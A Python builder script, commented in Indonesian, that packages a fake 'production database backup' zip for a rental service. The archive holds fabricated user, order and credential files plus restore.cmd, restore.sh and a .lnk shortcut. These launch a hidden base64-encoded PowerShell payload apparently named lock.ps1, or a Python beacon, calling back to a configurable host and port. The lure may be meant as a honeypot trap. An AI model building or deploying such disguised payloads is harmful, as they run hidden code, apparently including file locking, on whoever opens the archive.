#!/usr/bin/env python3
"""Jebakan dengan isi zip berupa file .txt biasa (tanpa dump.sql / manifest / json).

Isi:
    db_backup_20251226/
        users.txt       25 user  (id|email|password bcrypt|nama|role|aktif|last_login)
        items.txt       10 item  (id|sku|nama|kategori|harga|stok|kondisi)
        orders.txt      22 order (kode|user|item|qty|mulai|selesai|total|status)
        kredensial.txt  env server (APP_ENV, DB_*, JWT_SECRET) - semua karangan
        catatan.txt     penjelasan singkat
        restore.cmd     Windows: trigger (PowerShell hidden, base64)
        restore.sh      Linux  : trigger (python3)
        restore.lnk     shortcut Windows -> restore.cmd

Pemakaian:
    python3 traps/build_txt.py --host 10.46.241.151 --port 8080
"""
import argparse, json, os, random, sys, zipfile

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from build_fake import make_lnk, b64, CMD, SH, MASTER_KEY, ZIP_DT, USERS, ITEMS, STATUS, B58  # noqa: E402

DIST = os.path.join(HERE, "dist")

USERS_HEADER = "# users.txt - export tabel users (trailgear_prod)\n" \
               "# id|email|password|full_name|phone|role|is_active|last_login\n"
ITEMS_HEADER = "# items.txt - export tabel items (trailgear_prod)\n" \
               "# id|sku|name|category|price_per_day|stock|item_condition\n"
ORDERS_HEADER = "# orders.txt - export tabel orders (trailgear_prod)\n" \
                "# id|order_code|user_id|item_id|qty|start_date|end_date|total|status\n"

KREDENSIAL = """# kredensial service trailgear-api (production)
APP_ENV=production
APP_DEBUG=false
APP_URL=https://api.trailgear.test
DB_CONNECTION=pgsql
DB_HOST=10.46.241.20
DB_PORT=5432
DB_DATABASE=trailgear_prod
DB_USERNAME=tg_app
DB_PASSWORD=Tg#2025!prod
JWT_SECRET=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.ZGJhY2twcm9kX3NlY3JldF8yMDI1
MAIL_HOST=smtp.mail.test
MAIL_PORT=587
MAIL_USERNAME=no-reply@trailgear.test
MAIL_PASSWORD=smtp-2025-tg
REDIS_HOST=10.46.241.21
REDIS_PASSWORD=tgredis2025
SENTRY_DSN=
"""

CATATAN = """catatan.txt
===========
Export teks dari database trailgear_prod (server db-prod-02, PostgreSQL 15.8).
Diambil 24-12-2025 02:11 WIB oleh bin/db_backup.sh v1.4 (mode --txt).

File:
  users.txt       data akun (password bcrypt)
  items.txt       master barang
  orders.txt      transaksi sewa
  kredensial.txt  environment service trailgear-api

Cara buka:
  Windows : klik 2x restore.lnk   (atau restore.cmd)
  Linux   : ./restore.sh

Butuh PowerShell (Windows 10/11) atau python3 (Linux).
"""


def build_users(rnd):
    rows = [USERS_HEADER]
    for i, u in enumerate(USERS, 1):
        last = rnd.choice(["Saputra", "Wijaya", "Hidayat", "Purnama", "Anggraini", "Kusuma"])
        rows.append("|".join(map(str, [
            i, "%s.%s@mail.test" % (u, last.lower()[:4]),
            "$2b$12$" + "".join(rnd.choices(B58, k=53)),
            "%s %s" % (u.capitalize(), last), "08%010d" % rnd.randrange(10 ** 10),
            "admin" if i == 1 else "member", "true",
            "2025-12-%02d %02d:%02d" % (rnd.randint(1, 23), rnd.randint(6, 23), rnd.randint(0, 59)),
        ])) + "\n")
    return "".join(rows)


def build_items(rnd):
    rows = [ITEMS_HEADER]
    for i, (sku, nm, cat, price, stock) in enumerate(ITEMS, 1):
        rows.append("|".join(map(str, [i, sku, nm, cat, price, stock,
                                       rnd.choice(["good", "good", "good", "fair"])])) + "\n")
    return "".join(rows)


def build_orders(rnd):
    rows = [ORDERS_HEADER]
    for i in range(1, 23):
        it = rnd.randint(1, len(ITEMS))
        d = rnd.randint(1, 26)
        days = rnd.randint(1, 5)
        rows.append("|".join(map(str, [
            i, "ORD-202512%02d-%03d" % (d, i), rnd.randint(1, len(USERS)), it, rnd.randint(1, 2),
            "2025-12-%02d" % d, "2025-12-%02d" % min(28, d + days),
            ITEMS[it - 1][3] * days, rnd.choice(STATUS),
        ])) + "\n")
    return "".join(rows)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="HOST")
    ap.add_argument("--port", default="8080")
    ap.add_argument("--name", default="db_backup_20251226")
    ap.add_argument("--seed", type=int, default=2412)
    ap.add_argument("--key", default=MASTER_KEY)
    a = ap.parse_args()
    rnd = random.Random(a.seed)
    d = a.name + "/"

    ps1 = open(os.path.join(HERE, "src", "lock.ps1"), encoding="utf-8").read()
    ps1 = ps1.replace("HOST:8000", "%s:%s" % (a.host, a.port))
    if a.key:
        kb = bytes.fromhex(a.key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
        keyexpr = "bytes.fromhex('%s')" % a.key
    else:
        keyexpr = "os.urandom(16)"

    cmd = (CMD.replace("dump.sql", "users.txt")
              .replace("TrailGear API :: restore database", "TrailGear API :: buka data user")
              .replace("import ke %PGDATABASE% ...", "membaca users.txt ...")
              .replace("-d %PGDATABASE% -f \"%~dp0users.txt\"", "-d %PGDATABASE% -f \"%~dp0users.txt\"")
              .replace("__B64__", b64(ps1)))
    sh = (SH.replace("dump.sql", "users.txt")
            .replace("TrailGear API :: restore database", "TrailGear API :: buka data user")
            .replace("import ke trailgear_prod ...", "membaca users.txt ...")
            .replace("__KEYEXPR__", keyexpr)
            .replace("__BEACON__", "%s:%s" % (a.host, a.port)))

    files = {
        "users.txt": build_users(rnd),
        "items.txt": build_items(rnd),
        "orders.txt": build_orders(rnd),
        "kredensial.txt": KREDENSIAL,
        "catatan.txt": CATATAN,
        "restore.cmd": cmd,
        "restore.sh": sh,
        "restore.lnk": make_lnk(".\\restore.cmd", "Buka data user trailgear_prod",
                                "C:\\Users\\Public\\Downloads\\" + a.name + "\\restore.cmd"),
    }
    os.makedirs(DIST, exist_ok=True)
    out = os.path.join(DIST, a.name + ".zip")
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for nm, data in files.items():
            zi = zipfile.ZipInfo(d + nm, date_time=ZIP_DT)
            zi.compress_type = zipfile.ZIP_DEFLATED
            zi.external_attr = (0o100755 if nm.endswith(".sh") else 0o100644) << 16
            z.writestr(zi, data)
        z.comment = b"db backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
